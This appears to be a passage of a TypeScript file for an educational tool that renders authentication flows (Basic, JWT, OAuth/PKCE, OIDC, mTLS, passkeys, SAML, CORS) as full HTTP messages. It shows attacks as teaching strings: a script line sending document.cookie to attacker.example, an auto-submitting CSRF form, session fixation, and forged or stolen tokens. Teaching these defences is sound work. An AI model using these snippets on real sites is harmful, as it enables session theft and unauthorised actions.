import type { Trace, TraceStep, Tone, Wire } from '../lib/trace'
import { ACTOR_LABEL } from './methods'
import type { ActorId, AuthMethod, Flow, Message, Settings } from './methods'

/**
 * The same exchange with every message written out in full: the request
 * line, headers and body, the status, and what the receiver checked before
 * it answered. One step for each message of the flow. Names, tokens and
 * keys are invented; the PKCE pair is the example from RFC 7636.
 */

const VERIFIER = 'dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk'
const CHALLENGE = 'E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM'
const CODE = 'SplxlOBeZQQYbYS6WxSbIA'
const STATE = 'af0ifjsldkj'
const NONCE = 'n-0S6_WzA2Mj'
const API = 'api.shop.example'
const APP = 'shop.example'
const IDP = 'login.shop.example'
const LATER = 1798761600
const EARLIER = 1767225600

const json = (v: unknown) => JSON.stringify(v, null, 2).split('\n')
const b64url = (v: unknown) => btoa(JSON.stringify(v)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')
const form = (o: Record<string, string>) => Object.entries(o).map(([k, v], i) => `${i ? '&' : ''}${k}=${encodeURIComponent(v)}`)
const get = (path: string, host: string, ...headers: string[]) => [`GET ${path} HTTP/1.1`, `Host: ${host}`, ...headers]
const post = (path: string, host: string, type: string, body: string[], ...headers: string[]) => [`POST ${path} HTTP/1.1`, `Host: ${host}`, ...headers, `Content-Type: ${type}`, '', ...body]
const FORM = 'application/x-www-form-urlencoded'
const JSON_TYPE = 'Content-Type: application/json'

/** What a status tells the caller to do next. */
const MEANS: Record<string, string> = {
  '200 OK': 'It worked, and the answer is in the body',
  '201 Created': 'It worked, and something new exists',
  '204 No Content': 'It worked, and there is nothing more to say',
  '302 Found': 'Go to the address in the Location header',
  '400 Bad Request': 'The request itself is wrong; sending it again will not help',
  '401 Unauthorized': 'The caller has not proved who it is. Sign in, then try again',
  '403 Forbidden': 'The caller is known, but may not do this. Signing in again will not help',
  '429 Too Many Requests': 'Too fast. Wait as long as Retry-After says, then try again',
}

interface Written {
  lines: string[]
  code?: string
  /** A few words on what happens, for messages the flow does not explain itself. */
  text: string
  /** What the sender checked or did just before, inside itself. */
  check?: { tag?: string; lines: string[]; ok: boolean }
  /** Something the receiver finds when it opens the message. */
  opened?: { tag: string; lines: string[] }
  how?: string
  facts?: [string, string][]
}

type Writer = (m: Message, s: Settings, nth: number) => Written

const orders = json([{ id: '1000123', status: 'open', total: '39.90' }])
const unauthorized = (challenge: string) => ['HTTP/1.1 401 Unauthorized', `WWW-Authenticate: ${challenge}`]
const ok = (body: string[], ...headers: string[]) => ['HTTP/1.1 200 OK', ...headers, JSON_TYPE, '', ...body]
const mark = (good: boolean, what: string) => `${good ? 'pass' : 'FAIL'}  ${what}`

// ---------------------------------------------------------------- one writer for each method

const basic: Writer = (m, s) => {
  if (m.from === 'attacker') return { lines: ['Seen on the network:', 'Authorization: Basic YXNoYTpzM2NyZXQ=', '', 'After Base64 decoding:', 'asha:s3cret'], text: '', facts: [['Tools needed', 'None beyond reading the traffic; Base64 has no key']] }
  if (m.from === 'client') return m.detail?.startsWith('no ') ? { lines: get('/orders', API), text: 'The first try carries no credentials, so the client can find out what the server wants.', facts: [['Credentials', 'None yet']] } : { lines: get('/orders', API, 'Authorization: Basic YXNoYTpzM2NyZXQ='), text: '', opened: { tag: 'Decoded', lines: ['YXNoYTpzM2NyZXQ=', 'is Base64 for', 'asha:s3cret'] }, facts: [['Sent again', 'With every request, because the server remembers nothing']] }
  if (m.status === 'warn') return { lines: unauthorized('Basic realm="shop"'), text: '', check: { lines: [mark(false, 'Authorization header present')], ok: false } }
  const right = s.password === 'right'
  const check = { lines: ['user: asha', mark(right, 'password matches the stored hash')], ok: right }
  return right ? { lines: ok(orders), text: 'The password is right, so the API answers with the orders.', check } : { lines: unauthorized('Basic realm="shop"'), text: 'The password does not match. The answer does not say whether the name or the password was wrong, so it gives nothing away.', check }
}

const apikey: Writer = (m, s) => {
  if (m.from === 'client') {
    const lines = s.key === 'missing' ? get('/prices', API) : s.where === 'header' ? get('/prices', API, 'X-API-Key: demo_key_4f9a…') : get('/prices?api_key=demo_key_4f9a…', API)
    return { lines, text: s.key === 'missing' ? 'The app forgot its key.' : 'The app sends its key with the request, in a header made for it.', ...(s.where === 'query' && s.key !== 'missing' && { opened: { tag: 'Access log', lines: ['203.0.113.7 "GET /prices?api_key=demo_key_4f9a… HTTP/1.1" 200'] } }), facts: [['The key says', 'Which app is calling, not which person']] }
  }
  const known = s.key === 'valid'
  const lines = [mark(s.key !== 'missing', 'a key is present'), ...(s.key === 'missing' ? [] : [mark(known, 'the key is known and not revoked')]), ...(known ? [mark(s.rate === 'under', `calls this minute: ${s.rate === 'under' ? '12' : '101'} of 100`)] : [])]
  if (!known) return { lines: ['HTTP/1.1 401 Unauthorized', JSON_TYPE, '', ...json({ error: s.key === 'missing' ? 'missing_api_key' : 'api_key_revoked' })], text: '', check: { lines, ok: false } }
  if (s.rate === 'over') return { lines: ['HTTP/1.1 429 Too Many Requests', 'Retry-After: 30'], text: '', check: { lines, ok: false }, facts: [['Wait', '30 seconds, as Retry-After says']] }
  return { lines: ok(s.data === 'private' ? json([{ name: 'Asha', email: 'asha@shop.example' }]) : json([{ sku: 'TG11', price: '3.99' }])), text: s.data === 'private' ? 'The key is good, so the API returns personal data to anyone who holds the key.' : 'The key is good and under its limit, so the API returns the prices.', check: { lines, ok: true } }
}

const session: Writer = (m, s) => {
  const host = `Host: ${APP}`
  const attrs = `Path=/${s.secure === 'on' ? '; Secure' : ''}${s.httpOnly === 'on' ? '; HttpOnly' : ''}; SameSite=${s.sameSite}`
  const page = ['HTTP/1.1 200 OK', 'Content-Type: text/html', '', '<h1>Hello, Asha</h1>']
  if (m.label === 'POST /login') return { lines: post('/login', APP, FORM, form({ user: 'asha', password: '••••••••' })), text: 'The person sends the login form once. From here on the cookie stands in for the password.' }
  if (m.label === '302 to /account') return { lines: ['HTTP/1.1 302 Found', 'Location: /account', `Set-Cookie: __Host-sid=${s.rotate === 'on' || s.attack !== 'fixation' ? '9f2c41d7…' : 'KNOWN'}; ${attrs}`], text: '', check: { tag: 'Work', lines: ['password: matches', s.rotate === 'on' ? 'old session: destroyed, new ID made' : 'session: the old ID is kept', 'store: session → asha'], ok: true }, facts: [['Secure', s.secure === 'on' ? 'Sent over HTTPS only' : 'Missing: may be sent over plain HTTP'], ['HttpOnly', s.httpOnly === 'on' ? 'Scripts cannot read it' : 'Missing: any script can read it'], ['SameSite', s.sameSite === 'None' ? 'None: goes along with requests from any site' : `${s.sameSite}: stays off posts from other sites`]] }
  if (m.label.startsWith('Injected script')) return { lines: ['fetch("https://attacker.example/?c=" + document.cookie)', '', `document.cookie → ${s.httpOnly === 'on' ? '"" (HttpOnly hides it)' : '"__Host-sid=9f2c41d7…"'}`], text: '', how: 'Script running in the page' }
  if (m.label.startsWith('Page on another site')) return { lines: ['<form action="https://shop.example/transfer" method="post">', '  <input name="to" value="attacker">', '  <input name="amount" value="500">', '</form>', '<script>document.forms[0].submit()</script>'], text: 'The person visits another site while still signed in to the shop. The page posts a form to the shop by itself.', how: 'HTML from attacker.example' }
  if (m.label === 'POST /transfer') return { lines: post('/transfer', APP, FORM, form({ to: 'attacker', amount: '500' }), 'Origin: https://attacker.example', ...(s.sameSite === 'None' ? ['Cookie: __Host-sid=9f2c41d7…'] : [])), text: 'The browser attaches the cookie by itself, so the request looks signed in.', opened: { tag: 'Check', lines: [mark(s.sameSite === 'None', 'session cookie present'), ...(s.sameSite === 'None' ? [s.csrfToken === 'on' ? mark(false, 'CSRF token in the form: refused with 403') : 'skip  CSRF token: not used'] : ['refused: nobody is signed in'])] } }
  if (m.label.startsWith('Plants')) return { lines: ['document.cookie = "__Host-sid=KNOWN; Path=/; Secure"', '', 'The attacker now knows the ID the browser will use.'], text: 'Before the person signs in, the attacker gets a session ID of their own choice into the browser.', how: 'Script injected into one of the shop’s own pages', facts: [['The __Host- prefix', 'Stops sister sites from setting this cookie. A script on the site itself still can']] }
  if (m.from === 'attacker') return { lines: ['GET /account HTTP/1.1', host, `Cookie: __Host-sid=${m.label.includes('KNOWN') ? 'KNOWN' : '9f2c41d7…'}`], text: 'The attacker sends the session ID from their own computer. The cookie is all the app looks at.' }
  if (m.label === '302 to /login') return { lines: ['HTTP/1.1 302 Found', 'Location: /login'], text: 'The planted ID belongs to no session, so the attacker is sent to the login page.', check: { lines: [mark(false, 'session KNOWN exists')], ok: false } }
  if (m.label === 'GET /account') return { lines: ['GET /account HTTP/1.1', host, 'Cookie: __Host-sid=9f2c41d7…'], text: 'The browser adds the cookie to every request to this site by itself.' }
  if (m.status === 'attack' && m.to === 'browser') return { lines: ['HTTP/1.1 200 OK', JSON_TYPE, '', ...json({ moved: 500, to: 'attacker' })], text: '' }
  return { lines: page, text: m.status === 'attack' ? 'The app finds a valid session and shows the account. It cannot tell the attacker from Asha.' : 'The session is known, so the app shows Asha’s account.', check: { lines: ['pass  session found', 'signed in as: asha'], ok: true } }
}

const jwt: Writer = (m, s) => {
  const header = { alg: s.token === 'none' ? 'none' : 'RS256', typ: 'at+jwt', ...(s.token !== 'none' && { kid: '2026-12' }) }
  const claims = { iss: `https://${IDP}`, sub: 'asha', aud: s.token === 'otherAud' ? 'billing-api' : 'orders-api', exp: s.token === 'expired' ? EARLIER : LATER, ...(s.token === 'tampered' && { role: 'admin' }) }
  if (m.from === 'client')
    return {
      lines: get('/orders', API, 'Authorization: Bearer', `  ${b64url(header)}.`, `  ${b64url(claims)}.`, `  ${s.token === 'none' ? '(nothing here)' : 'cC4hiUPoj9Eet…'}`),
      text: '',
      opened: { tag: 'Decoded', lines: ['header', ...json(header), 'payload', ...json(claims), s.token === 'none' ? 'signature: none' : 'signature: 256 bytes, over header and payload'] },
      facts: [['Three parts', 'Header, payload and signature, joined by dots. Shown on lines of their own here'], ['Who can read it', 'Anyone who holds it; the signature protects it from changes, not from reading'], ['Valid until', s.token === 'expired' ? '1 January 2026, which has passed' : '1 January 2027 in this example. Real access tokens live for minutes']],
    }
  const bad = { tampered: s.token === 'tampered', none: s.token === 'none', expired: s.token === 'expired', other: s.token === 'otherAud' }
  const check = {
    lines: [
      bad.none ? (s.algs === 'RS256' ? mark(false, 'alg is RS256') : 'skip  alg: takes whatever the header says') : s.algs === 'RS256' ? mark(true, 'alg is RS256') : 'skip  alg: takes whatever the header says',
      ...(bad.none ? (s.algs === 'any' ? ['skip  signature: "none" needs none'] : []) : [mark(!bad.tampered, 'signature fits the public key 2026-12')]),
      ...(bad.none || bad.tampered ? [] : [mark(true, 'iss is https://login.shop.example'), s.aud === 'on' ? mark(!bad.other, 'aud is orders-api') : 'skip  aud', ...(bad.other && s.aud === 'on' ? [] : [s.exp === 'on' ? mark(!bad.expired, 'exp is in the future') : 'skip  exp'])]),
    ],
    ok: m.status === 'ok',
  }
  if (m.to === 'api') return { lines: check.lines, code: 'Valid', text: 'The API has the issuer’s public key already, so it checks everything itself and calls nobody.', facts: [['Where the key comes from', 'The issuer’s published key set, fetched now and then and kept']] }
  if (m.label.startsWith('401')) return { lines: unauthorized('Bearer error="invalid_token"'), text: '', check }
  return { lines: ok(orders), text: 'Every check passed, so the API answers for the person named in sub.', ...(m.status === 'attack' && { check: { ...check, ok: false } }) }
}

const oauth: Writer = (m, s, nth) => {
  const scope = s.scope === 'read' ? 'orders:read' : 'orders:read orders:write'
  const redirect = 'com.shop.app:/callback'
  const token = (n: number) => ok(json({ access_token: `at_${n}8f1c…`, token_type: 'Bearer', expires_in: 900, refresh_token: `rt_${n}77ab4c0e`, scope }), 'Cache-Control: no-store')
  const call = (n: number) => (s.call === 'read' ? get('/orders', API, `Authorization: Bearer at_${n}8f1c…`) : post('/orders', API, 'application/json', json({ sku: 'TG11', qty: 2 }), `Authorization: Bearer at_${n}8f1c…`))
  if (m.label === 'GET /authorize')
    return {
      lines: ['GET /authorize?response_type=code', '  &client_id=shop-app', `  &redirect_uri=${encodeURIComponent(redirect)}`, `  &scope=${encodeURIComponent(scope)}`, `  &state=${STATE}`, ...(s.pkce === 'on' ? [`  &code_challenge=${CHALLENGE}`, '  &code_challenge_method=S256'] : []), 'HTTP/1.1', `Host: ${IDP}`],
      text: '',
      how: 'HTTPS, in the phone’s browser',
      facts: [['state', 'A random value the app checks when the person comes back'], ['code_challenge', s.pkce === 'on' ? 'The hash of a secret the app keeps for the next step' : 'Not sent, so nothing ties the code to this app']],
    }
  if (m.from === 'user') return { lines: ['user: asha', 'password or passkey: checked', '', `Shop app wants to: ${scope}`, 'Asha chooses: Allow'], code: 'Approved', text: 'The person signs in at the authorization server itself. The app never sees the password.', how: 'The sign-in page' }
  if (m.label.startsWith('302')) return { lines: ['HTTP/1.1 302 Found', `Location: ${redirect}`, `  ?code=${CODE}`, `  &state=${STATE}`], text: '', facts: [['The code', 'Works once, and for a short time: RFC 6749 recommends 10 minutes at most']] }
  if (m.from === 'attacker') return { lines: post('/token', IDP, FORM, form({ grant_type: 'authorization_code', code: CODE, redirect_uri: redirect, client_id: 'shop-app' })), text: 'A bad app on the same phone caught the redirect. It has the code, and now tries to trade it for a token.', facts: [['What it lacks', s.pkce === 'on' ? 'The code_verifier, which never left the real app' : 'Nothing: the code is enough']] }
  if (m.label === '400 invalid_grant') return { lines: ['HTTP/1.1 400 Bad Request', JSON_TYPE, '', ...json({ error: 'invalid_grant' })], text: '', check: { lines: ['pass  code is known', mark(false, 'code_verifier fits the code_challenge')], ok: false } }
  if (m.detail === 'grant_type=refresh_token') return { lines: post('/token', IDP, FORM, form({ grant_type: 'refresh_token', refresh_token: 'rt_177ab4c0e', client_id: 'shop-app' })), text: '', facts: [['The person', 'Notices nothing; no new sign-in is needed']] }
  if (m.label === 'POST /token') return { lines: post('/token', IDP, FORM, form({ grant_type: 'authorization_code', code: CODE, redirect_uri: redirect, client_id: 'shop-app', ...(s.pkce === 'on' && { code_verifier: VERIFIER }) })), text: 'The app trades the code for tokens, straight with the server and not through the browser.', facts: s.pkce === 'on' ? [['code_verifier', 'The secret itself. The server hashes it and compares it with the challenge']] : [] }
  if (m.from === 'idp') {
    const renewed = m.detail?.startsWith('new')
    return { lines: token(renewed ? 2 : 1), text: m.status === 'attack' ? '' : renewed ? 'A new access token, and a new refresh token that replaces the old one.' : 'The app now holds a short-lived access token, and a refresh token to get the next one.', check: { lines: renewed ? ['pass  refresh token is known', 'old refresh token: no longer valid'] : ['pass  code is known, unused and in time', 'pass  redirect_uri is the same', ...(s.pkce === 'on' ? ['pass  code_verifier fits the code_challenge'] : ['skip  no PKCE to check'])], ok: m.status !== 'attack' }, facts: [['Valid for', '15 minutes (expires_in is in seconds)'], ['May do', scope]] }
  }
  if (m.from === 'client') return { lines: call(nth ? 2 : m.label.startsWith('Retries') ? 2 : 1), text: m.label.startsWith('Retries') ? 'The same request again, now with the new token.' : 'The app calls the API and shows its access token.' }
  const need = s.call === 'read' ? 'orders:read' : 'orders:write'
  if (m.label.startsWith('401')) return { lines: unauthorized('Bearer error="invalid_token", error_description="The access token expired"'), text: '', check: { lines: [mark(false, 'token is still valid')], ok: false } }
  if (m.label.startsWith('403')) return { lines: ['HTTP/1.1 403 Forbidden', 'WWW-Authenticate: Bearer error="insufficient_scope", scope="orders:write"'], text: '', check: { lines: ['pass  token is valid', `token has: ${scope}`, mark(false, `scope includes ${need}`)], ok: false } }
  return { lines: s.call === 'read' ? ok(orders) : ['HTTP/1.1 201 Created', 'Location: /orders/1000124', JSON_TYPE, '', ...json({ id: '1000124', status: 'open' })], text: `The token is valid and has ${need}, so the API does it.`, check: { lines: ['pass  token is valid', mark(true, `scope includes ${need}`)], ok: true } }
}

const oidc: Writer = (m, s) => {
  const claims = { iss: `https://${IDP}`, sub: '248289761001', aud: s.idToken === 'otherApp' ? 'other-app' : 'shop-web', exp: LATER, email: 'asha@shop.example', ...(s.idToken === 'replay' ? { nonce: 'old-Zk81' } : s.nonce === 'on' && { nonce: NONCE }) }
  if (m.label === 'GET /authorize') return { lines: ['GET /authorize?response_type=code', '  &client_id=shop-web', `  &redirect_uri=${encodeURIComponent(`https://${APP}/callback`)}`, '  &scope=openid%20email', `  &state=${STATE}`, ...(s.nonce === 'on' ? [`  &nonce=${NONCE}`] : []), 'HTTP/1.1', `Host: ${IDP}`], text: '', facts: [['state', 'Ties the way back to this browser'], ['nonce', s.nonce === 'on' ? 'Must come back inside the ID token' : 'Not sent']] }
  if (m.from === 'user') return { lines: ['user: asha@shop.example', 'password or passkey: checked'], code: 'Signed in', text: 'The person signs in where they already have an account. The shop never sees the password.', how: 'The sign-in page' }
  if (m.label.startsWith('302')) return { lines: ['HTTP/1.1 302 Found', `Location: https://${APP}/callback`, `  ?code=${CODE}`, `  &state=${STATE}`], text: 'The identity provider sends the browser back with a code that works once.' }
  if (m.label === 'GET /callback') return { lines: get(`/callback?code=${CODE}&state=${STATE}`, APP, 'Cookie: __Host-login=…'), text: 'The browser hands the code to the shop. The shop compares state with the one it gave this browser.', opened: { tag: 'Check', lines: ['pass  state is the one from this browser'] } }
  if (m.label === 'POST /token') return { lines: post('/token', IDP, FORM, form({ grant_type: 'authorization_code', code: CODE, redirect_uri: `https://${APP}/callback` }), `Authorization: Basic ${btoa('shop-web:(secret)').slice(0, 14)}…`), text: 'The shop trades the code for tokens, from server to server, and proves which app it is with its own secret.' }
  if (m.from === 'idp') return { lines: ok(json({ access_token: 'at_18f1c…', token_type: 'Bearer', expires_in: 900, id_token: `${b64url({ alg: 'RS256', kid: '2026-12' })}.${b64url(claims).slice(0, 24)}….cC4hiUPo…` }), 'Cache-Control: no-store'), text: s.idToken === 'ok' ? 'The ID token says who signed in, for which app, and when.' : s.idToken === 'otherApp' ? 'The ID token that arrives was issued for another app.' : 'The ID token that arrives is an old one that someone kept.', opened: { tag: 'ID token', lines: json(claims) } }
  const checks = ['pass  signature fits the provider’s public key', 'pass  iss is https://login.shop.example', s.aud === 'on' ? mark(s.idToken !== 'otherApp', 'aud is shop-web') : 'skip  aud', ...(s.aud === 'on' && s.idToken === 'otherApp' ? [] : ['pass  exp is in the future', s.nonce === 'on' ? mark(s.idToken !== 'replay', `nonce is ${NONCE}`) : 'skip  nonce'])]
  if (m.label === 'Login refused') return { lines: ['HTTP/1.1 401 Unauthorized', 'Content-Type: text/html', '', '<p>We could not sign you in. Please try again.</p>'], code: '401 Unauthorized', text: '', check: { lines: checks, ok: false } }
  return { lines: ['HTTP/1.1 302 Found', 'Location: /account', 'Set-Cookie: __Host-sid=9f2c41d7…; Path=/; Secure; HttpOnly; SameSite=Lax'], code: '302 Found', text: 'The app starts its own session. From here on the cookie does the work, not the ID token.', check: { lines: checks, ok: m.status === 'ok' }, facts: [['Signed in as', m.status === 'attack' ? 'Whoever the token names, right or not' : 'asha@shop.example, known by iss and sub together']] }
}

const mtls: Writer = (m, s) => {
  const hello = ['ClientHello            → TLS 1.3', 'ServerHello            ←', 'CertificateRequest     ← “show me yours too”', 'Certificate, Verify    ← api.shop.example']
  const token = { iss: `https://${IDP}`, sub: 'partner-7', aud: 'payouts-api', ...(s.bound === 'bound' && { cnf: { 'x5t#S256': 'bwcK0esc3ACC3DB2Y5_lESsXE8o9ltc05O89jdN-dg2' } }) }
  if (m.label === 'TLS handshake') return { lines: [...hello, s.cert === 'none' ? 'Certificate            → (empty)' : 'Certificate            → CN=partner-7, issuer: itself'], text: s.cert === 'none' ? 'The server asks for a certificate, and the client has none to show.' : 'The client shows a certificate it made itself. Nobody the server trusts has signed it.', how: 'TLS 1.3 over TCP, port 443' }
  if (m.label === 'Handshake fails') return { lines: [`TLS alert: ${s.cert === 'none' ? 'certificate_required (116)' : 'unknown_ca (48)'}`, 'connection closed'], code: s.cert === 'none' ? 'certificate_required' : 'unknown_ca', text: '', check: { lines: [mark(s.cert !== 'none', 'a client certificate is present'), ...(s.cert === 'none' ? [] : [mark(false, 'it chains to the trusted CA')])], ok: false }, how: 'TLS alert', facts: [['HTTP status', 'None: it ended before any HTTP was sent']] }
  if (m.label.startsWith('TLS handshake')) return { lines: [...hello, 'Certificate            → CN=partner-7, issuer: Shop Partner CA', 'CertificateVerify      → signed with the client’s private key', 'Finished               → both sides ready'], code: 'Connected', text: 'Both sides show a certificate and sign the handshake, which proves that they hold the private key that goes with it.', how: 'TLS 1.3 over TCP, port 443', opened: { tag: 'Check', lines: ['pass  the certificate chains to Shop Partner CA', 'pass  not expired, not revoked', 'pass  the signature fits the certificate'] } }
  if (m.to === 'api') return { lines: get('/payouts', API, 'Authorization: Bearer at_18f1c…'), text: m.from === 'attacker' ? 'The attacker has the token, but not the private key of the client’s certificate.' : 'The request travels inside the connection that already proved who the client is.', how: m.from === 'attacker' ? 'HTTPS, with another certificate' : 'HTTPS, with the client’s certificate', opened: { tag: 'In the token', lines: json(token) } }
  const stolen = m.to === 'attacker'
  const check = { lines: ['pass  token is valid', s.bound === 'bound' ? mark(!stolen, 'x5t#S256 is the thumbprint of this connection’s certificate') : 'skip  token is not bound to a certificate'], ok: !stolen }
  return m.label.startsWith('401') ? { lines: unauthorized('Bearer error="invalid_token"'), text: '', check } : { lines: ok(json([{ id: 'po_81', amount: '1200.00' }])), text: 'The certificate and the token belong together, so the API answers.', check }
}

const passkey: Writer = (m, s) => {
  const fake = s.site === 'phish'
  const site = fake ? 'sh0p-login.example' : APP
  const options = { publicKey: { challenge: 'Zk9xT2pQ…', rpId: APP, allowCredentials: [], userVerification: 'required' } }
  if (m.label === 'Opens the sign-in page') return { lines: get('/login', site), text: fake ? 'A link in a message leads to a page that looks like the shop, on another address.' : 'The person opens the sign-in page of the real site.', facts: [['Address', site]] }
  if (m.label === 'Types the password') return { lines: ['password: ••••••••'], text: `The person types the password into the page at ${site}.`, how: 'Keyboard' }
  if (m.label === 'POST /login') return { lines: post('/login', site, FORM, form({ user: 'asha', password: '••••••••' })), text: fake ? 'The form sends the password to whoever runs the page, which is the attacker.' : 'The password itself goes to the site, which compares it with a stored hash.' }
  if (m.label.startsWith('Signs in at the real site')) return { lines: post('/login', APP, FORM, form({ user: 'asha', password: '(as typed on the fake site)' })), text: '' }
  if (m.label === 'Asks for a passkey') return { lines: ['navigator.credentials.get(', ...json(options), ')'], text: 'The fake page asks the browser for the shop’s passkey, just as the real site would.', how: 'Script in the page' }
  if (m.label === 'No passkey for this site') return { lines: ['SecurityError: the relying party ID "shop.example"', `does not belong to "${site}"`], code: 'SecurityError', text: '', how: 'Answer inside the browser', check: { lines: ['page:  https://sh0p-login.example', 'rpId:  shop.example', mark(false, 'the page belongs to the rpId')], ok: false } }
  if (m.label === 'Sends a challenge') return { lines: ok(json(options)), text: 'The site sends a random value that is used once, so an old answer cannot be sent again.', code: '200 OK' }
  if (m.from === 'user') return { lines: ['“Use your passkey for shop.example?”', 'fingerprint: matches'], code: 'Unlocked', text: 'The fingerprint, face or PIN stays on the device. It only unlocks the private key.', how: 'On the device' }
  if (m.label === 'Signed challenge') return { lines: post('/login/passkey', APP, 'application/json', json({ id: 'mK3p…', type: 'public-key', response: { clientDataJSON: 'eyJ0eXBl…', authenticatorData: 'SZYN5YgO…', signature: 'MEUCIQDx…' } })), text: 'The browser sends the signature, not a secret. It names the site it was made for inside the signed data.', opened: { tag: 'Decoded', lines: ['clientDataJSON', ...json({ type: 'webauthn.get', challenge: 'Zk9xT2pQ…', origin: `https://${APP}` })] } }
  const key = m.label.startsWith('Verifies')
  return { lines: ['HTTP/1.1 302 Found', 'Location: /account', 'Set-Cookie: __Host-sid=9f2c41d7…; Path=/; Secure; HttpOnly; SameSite=Lax'], code: '302 Found', text: key ? 'The site checks the signature with the public key it stored. If the site is ever broken into, that key helps nobody to sign in.' : 'The password matches, so the site starts a session.', check: { lines: key ? ['pass  challenge is the one just sent', 'pass  origin is https://shop.example', 'pass  signature fits the stored public key'] : ['pass  password matches the stored hash'], ok: true } }
}

const TOOL = 'travel.example'
const SSO = 'sso.shop.example'

const saml: Writer = (m, s) => {
  const name = s.response === 'changed' ? 'boss@shop.example' : 'priya@shop.example'
  const old = s.response === 'replay'
  const statement = [`<Response InResponseTo="${old ? '_77c0' : '_a81f'}">`, `  <Issuer>https://${SSO}</Issuer>`, '  <Signature>…</Signature>', `  <NameID>${name}</NameID>`, `  <Conditions NotOnOrAfter="2026-12-${old ? '18' : '25'}T08:05:00Z">`, `    <Audience>https://${s.response === 'otherApp' ? 'wiki.example' : TOOL}/saml</Audience>`, '</Response>']
  if (m.label.startsWith('PATCH')) return { lines: [`PATCH /scim/v2/Users/2819c223 HTTP/1.1`, `Host: ${TOOL}`, 'Authorization: Bearer …', 'Content-Type: application/scim+json', '', ...json({ schemas: ['urn:ietf:params:scim:api:messages:2.0:PatchOp'], Operations: [{ op: 'replace', path: 'active', value: false }] })], text: '' }
  if (m.label === '204 No Content') return { lines: ['HTTP/1.1 204 No Content'], text: 'The tool has deactivated the account. No person had to think of it.' }
  if (m.label === 'GET /invoices') return s.person === 'left' ? { lines: get('/invoices', TOOL, 'Cookie: __Host-sid=5b0e77…'), text: 'The browser was never signed out, so it still sends the session from yesterday.' } : { lines: get('/invoices', TOOL), text: 'Priya opens the tool. It does not know her yet.' }
  if (m.label === '401 Unauthorized') return { lines: ['HTTP/1.1 401 Unauthorized', 'Content-Type: text/html', '', '<p>Please sign in.</p>'], text: '', check: { lines: ['pass  session exists', mark(false, 'the account is active')], ok: false } }
  if (m.label === '200 OK') return { lines: ok(json([{ invoice: '4711', total: '1200.00' }])), text: '', check: { lines: ['pass  session exists', 'skip  is the account still wanted? nobody has said'], ok: true } }
  if (m.label.startsWith('302')) return { lines: ['HTTP/1.1 302 Found', `Location: https://${SSO}/saml`, '  ?SAMLRequest=fZFfa8Iw…', '  &RelayState=%2Finvoices'], text: '', opened: { tag: 'Decoded', lines: ['<AuthnRequest ID="_a81f">', `  <Issuer>https://${TOOL}/saml</Issuer>`, '</AuthnRequest>'] }, facts: [['RelayState', 'Where Priya wanted to go, for afterwards']] }
  if (m.from === 'user') return { lines: ['user: priya@shop.example', 'passkey: checked'], code: 'Signed in', text: 'Priya signs in at her own company. The tool never sees a password.', how: 'The sign-in page' }
  if (m.from === 'idp') return { lines: ['HTTP/1.1 200 OK', 'Content-Type: text/html', '', `<form method="post" action="https://${TOOL}/saml/acs">`, '  <input name="SAMLResponse" value="PHNhbWxwOl…">', '</form>', '<script>document.forms[0].submit()</script>'], code: '200 OK', text: 'The provider signs a statement and lets the browser carry it. The two servers do not talk to each other.' }
  if (m.label === 'POST /saml/acs') return { lines: post('/saml/acs', TOOL, FORM, ['SAMLResponse=PHNhbWxwOl…', '&RelayState=%2Finvoices']), text: s.response === 'ok' ? 'The browser delivers the statement.' : 'What arrives is not what the provider made for this sign-in.', opened: { tag: 'Decoded', lines: statement } }
  const checks = [s.signature === 'on' ? mark(s.response !== 'changed', 'signature fits the provider’s certificate') : 'skip  signature', ...(s.response === 'changed' && s.signature === 'on' ? [] : [s.aud === 'on' ? mark(s.response !== 'otherApp', `audience is https://${TOOL}/saml`) : 'skip  audience', ...(s.response === 'otherApp' && s.aud === 'on' ? [] : [s.once === 'on' ? mark(!old, 'in time, and answers request _a81f') : 'skip  time and single use'])])]
  if (m.label === 'Login refused') return { lines: ['HTTP/1.1 401 Unauthorized', 'Content-Type: text/html', '', '<p>We could not sign you in. Please try again.</p>'], code: '401 Unauthorized', text: '', check: { lines: checks, ok: false } }
  return { lines: ['HTTP/1.1 302 Found', 'Location: /invoices', 'Set-Cookie: __Host-sid=5b0e77…; Path=/; Secure; HttpOnly; SameSite=Lax'], code: '302 Found', text: 'The tool starts its own session, and does not ask the provider again until it ends.', check: { lines: checks, ok: m.status === 'ok' }, facts: [['Signed in as', name]] }
}

const cors: Writer = (m, s) => {
  const strange = s.page === 'strange'
  const origin = strange ? 'https://quiz.example' : 'https://shop.example'
  const cookies = s.cookies === 'on'
  const allowed = s.allow === 'star' ? '*' : s.allow === 'echo' || (s.allow === 'list' && !strange) ? origin : undefined
  const headers = [...(allowed ? [`Access-Control-Allow-Origin: ${allowed}`, ...(cookies && allowed !== '*' ? ['Access-Control-Allow-Credentials: true'] : []), ...(allowed !== '*' ? ['Vary: Origin'] : [])] : [])]
  if (m.label.startsWith('OPTIONS')) return { lines: ['OPTIONS /orders HTTP/1.1', `Host: ${API}`, `Origin: ${origin}`, 'Access-Control-Request-Method: POST', 'Access-Control-Request-Headers: content-type'], text: '', facts: [['Who sends it', 'The browser by itself. The code in the page does not see it'], ['Cookies and tokens', 'Never sent with this question']] }
  if (m.label === '204 No Content') return { lines: ['HTTP/1.1 204 No Content', ...headers, ...(allowed ? ['Access-Control-Allow-Methods: POST', 'Access-Control-Allow-Headers: Content-Type', 'Access-Control-Max-Age: 600'] : [])], text: allowed ? 'The API says which origin, method and headers it accepts.' : 'The API answers, and does not mention this origin.', facts: allowed ? [['Max-Age', 'The browser may remember this answer for 10 minutes']] : [] }
  if (m.from === 'browser' && m.to === 'api') return { lines: s.call === 'json' ? post('/orders', API, 'application/json', json({ sku: 'TG11', qty: 2 }), `Origin: ${origin}`, ...(cookies ? ['Cookie: __Host-sid=9f2c41d7…'] : [])) : get('/orders', API, `Origin: ${origin}`, ...(cookies ? ['Cookie: __Host-sid=9f2c41d7…'] : [])), text: 'The page’s own request goes out.' }
  if (m.from === 'api') return { lines: [s.call === 'json' ? 'HTTP/1.1 201 Created' : 'HTTP/1.1 200 OK', ...headers, JSON_TYPE, '', ...(s.call === 'json' ? json({ id: '1000124', status: 'open' }) : orders)], text: 'The API does its work and answers. Whether the page may read it is for the browser to decide.' }
